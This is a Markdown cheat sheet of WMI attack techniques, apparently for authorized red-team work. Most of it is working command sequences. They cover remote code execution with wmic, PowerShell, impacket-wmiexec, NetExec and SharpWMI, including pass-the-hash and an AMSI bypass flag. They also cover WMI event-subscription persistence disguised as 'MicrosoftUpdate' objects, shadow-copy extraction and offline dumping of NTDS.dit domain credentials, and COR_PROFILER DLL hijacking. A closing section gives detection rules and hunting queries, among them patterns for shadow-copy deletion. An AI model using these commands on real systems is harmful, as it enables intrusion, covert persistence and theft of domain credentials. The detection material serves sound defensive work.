# WMI Attacks

Windows Management Instrumentation (WMI) enables local and remote administration over DCOM/RPC (`135` + dynamic RPC ports) or WinRM/CIM (`5985`/`5986`). In authorized engagements, WMI supports host reconnaissance, remote execution (`Win32_Process.Create`), fileless Event Subscription persistence (`OBJECTS.DATA`), offline `NTDS.dit` extraction via `Win32_ShadowCopy`, and environment/registry manipulation.

---

## 1. Architecture, Namespaces & WQL Basics

```text
Consumer (wmic.exe / PowerShell / impacket-wmiexec / SharpWMI)
   └──▶ CIMOM (winmgmt.exe) ──▶ WMI Repository (C:\Windows\System32\wbem\repository\OBJECTS.DATA)
             └──▶ Providers (Win32_Process -> cimwin32.dll | Win32_ShadowCopy -> vss.dll)
```

| Namespace / Class | Purpose |
|---|---|
| `root\cimv2` (`Win32_Process`, `Win32_Service`, `Win32_UserAccount`, `Win32_ShadowCopy`, `Win32_OperatingSystem`, `Win32_ComputerSystem`, `Win32_NetworkAdapterConfiguration`) | Host enumeration, process execution (`T1047`), and Volume Shadow Copy operations (`T1003.003` / `T1490`) |
| `root\subscription` (`__EventFilter`, `CommandLineEventConsumer`, `ActiveScriptEventConsumer`, `__FilterToConsumerBinding`) | Permanent WMI Event Subscriptions stored in `OBJECTS.DATA` (`T1546.003`) |
| `root\SecurityCenter2` (`AntiVirusProduct`) | Enumerate installed AV/EDR products |
| `root\default` (`StdRegProv`) | Registry reads/writes via WMI (e.g., user-level `COR_PROFILER` hijacking, `T1574.012`) |
| `root\MicrosoftDNS` / `root\MSCluster` | DNS server and failover cluster discovery |

```sql
-- Common WQL triggers and queries
SELECT * FROM __InstanceCreationEvent WITHIN 5
SELECT * FROM __InstanceModificationEvent WITHIN 60
SELECT * FROM __InstanceDeletionEvent WITHIN 5
SELECT * FROM Win32_Process WHERE Name='explorer.exe'
SELECT * FROM Win32_UserAccount WHERE LocalAccount=True
SELECT * FROM Win32_Service WHERE State='Running'
SELECT * FROM Win32_NetworkAdapterConfiguration WHERE IPEnabled=True
```

---

## 2. Reconnaissance & Remote Execution

> **Process tree indicator:** Remote WMI spawns child processes under `WmiPrvSE.exe` (e.g., `wmiprvse.exe -> cmd.exe` or `powershell.exe`), leaving `Event ID 4688` / `Sysmon 1`, `4648` (explicit creds), `4624 Type 3`, and `Sysmon 3` (`TCP 135`).

```cmd
:: Local and remote wmic.exe enumeration & execution (output is NOT returned; redirect if needed)
wmic computersystem get Name, Domain, UserName, TotalPhysicalMemory
wmic os get Caption, Version, BuildNumber, SystemDirectory
wmic process get Name, ProcessId, ParentProcessId, ExecutablePath
wmic service get Name, State, StartMode, PathName
wmic /namespace:\\root\SecurityCenter2 path AntiVirusProduct get displayName, productState
wmic /node:<TARGET_IP> /user:'<DOMAIN>\<USERNAME>' /password:'<PASSWORD>' os get Caption, BuildNumber
wmic /node:<TARGET_IP> /user:'<DOMAIN>\<USERNAME>' /password:'<PASSWORD>' process call create "cmd /c whoami > C:\Windows\Temp\out.txt"
```

```powershell
# PowerShell CIM / WMI enumeration & execution (DCOM for port 135 vs default WS-Man 5985)
Get-CimInstance -ClassName Win32_ComputerSystem
Get-CimInstance -ClassName Win32_Process | Select-Object Name, ProcessId, ParentProcessId
Get-WmiObject -Namespace root\SecurityCenter2 -Class AntiVirusProduct | Select-Object displayName, productState
Get-WmiObject -Class Win32_ComputerSystem | Where-Object { $_.DomainRole -ge 4 }

$sec = ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force
$cred = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', $sec)
$opt = New-CimSessionOption -Protocol DCOM
$sess = New-CimSession -ComputerName <TARGET_IP> -Credential $cred -SessionOption $opt
Invoke-CimMethod -ClassName Win32_Process -MethodName Create -CimSession $sess -Arguments @{CommandLine='cmd.exe /c whoami > C:\Windows\Temp\out.txt'}
Invoke-WmiMethod -Class Win32_Process -Name Create -ComputerName <TARGET_IP> -Credential $cred -ArgumentList 'cmd.exe /c ipconfig > C:\Windows\Temp\out.txt'
```

```bash
# Impacket wmiexec & NetExec (Password, PtH, Kerberos, stealth -nooutput / -silentcommand)
impacket-wmiexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' 'whoami /all'
impacket-wmiexec -hashes ':<NT_HASH>' '<DOMAIN>/<USERNAME>@<TARGET_IP>'
KRB5CCNAME='<CCACHE_FILE>' impacket-wmiexec -k -no-pass '<DOMAIN>/<USERNAME>@<TARGET_HOST>'
impacket-wmiexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' -nooutput -silentcommand 'powershell -enc <BASE64_CMD>'

nxc wmi <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc wmi <TARGET_IP> -u '<USERNAME>' -H '<NT_HASH>' -X 'Get-Process'
nxc smb <SUBNET>/24 -u '<USERNAME>' -p '<PASSWORD>' --wmi "SELECT Caption, BuildNumber FROM Win32_OperatingSystem"
nxc smb <SUBNET>/24 -u '<USERNAME>' -p '<PASSWORD>' --wmi "SELECT displayName FROM AntiVirusProduct" --wmi-namespace "root\\SecurityCenter2"
```

```cmd
:: SharpWMI (.NET / execute-assembly)
.\SharpWMI.exe action=exec computername=<TARGET_HOST> command="whoami" result=true
.\SharpWMI.exe action=exec computername=<TARGET_HOST> command="powershell -c Get-Process" amsi=disable result=true
.\SharpWMI.exe action=query computername=<TARGET_HOST> query="select * from win32_process"
```

---

## 3. WMI Event Subscription Persistence (`T1546.003`)

Permanent WMI subscriptions bind an `__EventFilter` trigger, a `CommandLineEventConsumer` or `ActiveScriptEventConsumer` action, and a `__FilterToConsumerBinding` inside `OBJECTS.DATA`.

### Creation via PowerShell, `wmic.exe`, `mofcomp.exe` & `SharpWMI`

```powershell
# PowerShell New-CimInstance (fires ~4-5 min after boot)
$Filter = New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property @{
    Name = 'MicrosoftUpdateFilter'; EventNameSpace = 'root\CimV2'; QueryLanguage = 'WQL'
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System' AND TargetInstance.SystemUpTime >= 240 AND TargetInstance.SystemUpTime < 325"
}
$Consumer = New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property @{
    Name = 'MicrosoftUpdateConsumer'; CommandLineTemplate = '<PAYLOAD_PATH>'
}
New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property @{
    Filter = [Ref]$Filter; Consumer = [Ref]$Consumer
}
```

```cmd
:: wmic.exe subscription creation
wmic /NAMESPACE:"\\root\subscription" PATH __EventFilter CREATE Name="MicrosoftUpdateFilter", EventNameSpace="root\cimv2", QueryLanguage="WQL", Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
wmic /NAMESPACE:"\\root\subscription" PATH CommandLineEventConsumer CREATE Name="MicrosoftUpdateConsumer", CommandLineTemplate="<PAYLOAD_PATH>"
wmic /NAMESPACE:"\\root\subscription" PATH __FilterToConsumerBinding CREATE Filter="__EventFilter.Name=""MicrosoftUpdateFilter""", Consumer="CommandLineEventConsumer.Name=""MicrosoftUpdateConsumer"""

:: MOF compilation (compile then remove .mof source file; persistence remains in OBJECTS.DATA)
mofcomp.exe C:\Windows\Temp\persistence.mof & del C:\Windows\Temp\persistence.mof

:: SharpWMI subscription
.\SharpWMI.exe action=subscribe computername=<TARGET_HOST> eventname="WindowsUpdate" query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'" command="<PAYLOAD_PATH>"
```

```text
// Example persistence.mof structure (#PRAGMA NAMESPACE ("\\\\.\\root\\subscription"))
// instance of __EventFilter as $EventFilter { Name="..."; EventNamespace="root\\cimv2"; QueryLanguage="WQL"; Query="..."; };
// instance of CommandLineEventConsumer as $Consumer { Name="..."; RunInteractively=false; CommandLineTemplate="<PAYLOAD_PATH>"; };
// instance of __FilterToConsumerBinding { Filter=$EventFilter; Consumer=$Consumer; };
```

### Verification & Mandatory Cleanup

```powershell
# Inspect active filters, consumers, and bindings
Get-CimInstance -Namespace root/subscription -ClassName __EventFilter
Get-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer
Get-CimInstance -Namespace root/subscription -ClassName ActiveScriptEventConsumer
Get-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding

# Remove subscription artifacts cleanly
$filter = Get-WmiObject -Namespace root\subscription -Class __EventFilter -Filter "Name='MicrosoftUpdateFilter'"
$consumer = Get-WmiObject -Namespace root\subscription -Class CommandLineEventConsumer -Filter "Name='MicrosoftUpdateConsumer'"
$binding = Get-WmiObject -Namespace root\subscription -Query "REFERENCES OF {$($consumer.__RELPATH)} WHERE ResultClass = __FilterToConsumerBinding"
$binding.Delete(); $consumer.Delete(); $filter.Delete()
```

```bash
# Forensic check on offline OBJECTS.DATA copy
python3 PyWMIPersistenceFinder.py OBJECTS.DATA
```

---

## 4. `Win32_ShadowCopy` (`NTDS.dit`) & `COR_PROFILER` Registry Hijack

### Extracting `NTDS.dit` via WMI Volume Shadow Copy (`T1003.003`)

```powershell
# Local on DC (Domain Admin / DC Admin) — clean up symlink & shadow copy immediately afterward
$ShadowCopy = (Get-WmiObject -List Win32_ShadowCopy).Create('C:\', 'ClientAccessible')
$Shadow = Get-WmiObject Win32_ShadowCopy | Where-Object { $_.ID -eq $ShadowCopy.ShadowID }
$DeviceObj = $Shadow.DeviceObject + '\'
cmd /c mklink /d C:\shadow $DeviceObj
Copy-Item 'C:\shadow\Windows\NTDS\ntds.dit' 'C:\Windows\Temp\ntds.dit'
Copy-Item 'C:\shadow\Windows\System32\config\SYSTEM' 'C:\Windows\Temp\SYSTEM'
Copy-Item 'C:\shadow\Windows\System32\config\SECURITY' 'C:\Windows\Temp\SECURITY'
cmd /c rmdir C:\shadow
$Shadow.Delete()
```

```bash
# Parse extracted NTDS.dit + SYSTEM + SECURITY offline
impacket-secretsdump -ntds ntds.dit -system SYSTEM -security SECURITY LOCAL
pypykatz registry --system SYSTEM --ntds ntds.dit dumpall
```

### User-Level `COR_PROFILER` Persistence (`StdRegProv`)

```powershell
# Loads COM DLL into every user .NET process via HKCU\Environment (no admin needed)
$reg = Get-WmiObject -Namespace root\default -Class StdRegProv
$HKCU = 2147483649
$reg.SetStringValue($HKCU, 'Environment', 'COR_ENABLE_PROFILING', '1')
$reg.SetStringValue($HKCU, 'Environment', 'COR_PROFILER', '<CLSID_GUID>')
$reg.SetStringValue($HKCU, 'Environment', 'COR_PROFILER_PATH', '<DLL_PATH>')
```

---

## 5. Detection, Sysmon Configuration & Threat Hunting

- **Event IDs:** `4688` / `Sysmon 1` (`wmic.exe` with `/node` or `process call create`; `wmiprvse.exe` spawning `cmd.exe`/`powershell.exe`), `4648` (explicit credentials), `4624 Type 3` (remote network logon), `Sysmon 3` (`TCP 135`), `Sysmon 19`/`20`/`21` (WMI Filter / Consumer / Binding), `Microsoft-Windows-WMI-Activity/Operational`, `1102` (log cleared).
- **VSS Deletion Monitoring (`T1490`):** Alert on `wmic.exe shadowcopy delete`, `vssadmin.exe delete shadows /all /quiet`, `wbadmin delete catalog`, or `Win32_ShadowCopy` `.Delete()` calls (`DeviceProcessEvents | where FileName has_any ("vssadmin.exe","wmic.exe") and ProcessCommandLine contains "shadow" and ProcessCommandLine contains "delete"`).

```xml
<!-- Sysmon WMI monitoring rules -->
<RuleGroup name="" groupRelation="or">
  <WmiEvent onmatch="include"><Operation condition="is">Created</Operation></WmiEvent>
  <ProcessCreate onmatch="include"><ParentImage condition="end with">wmiprvse.exe</ParentImage></ProcessCreate>
  <ProcessCreate onmatch="include"><Image condition="end with">wmic.exe</Image><CommandLine condition="contains">/node:</CommandLine></ProcessCreate>
</RuleGroup>
```

```sql
-- Splunk threat hunting queries
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
| where ParentImage LIKE "%wmiprvse.exe%" AND (Image LIKE "%cmd.exe%" OR Image LIKE "%powershell.exe%")
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode IN (19, 20, 21)
```
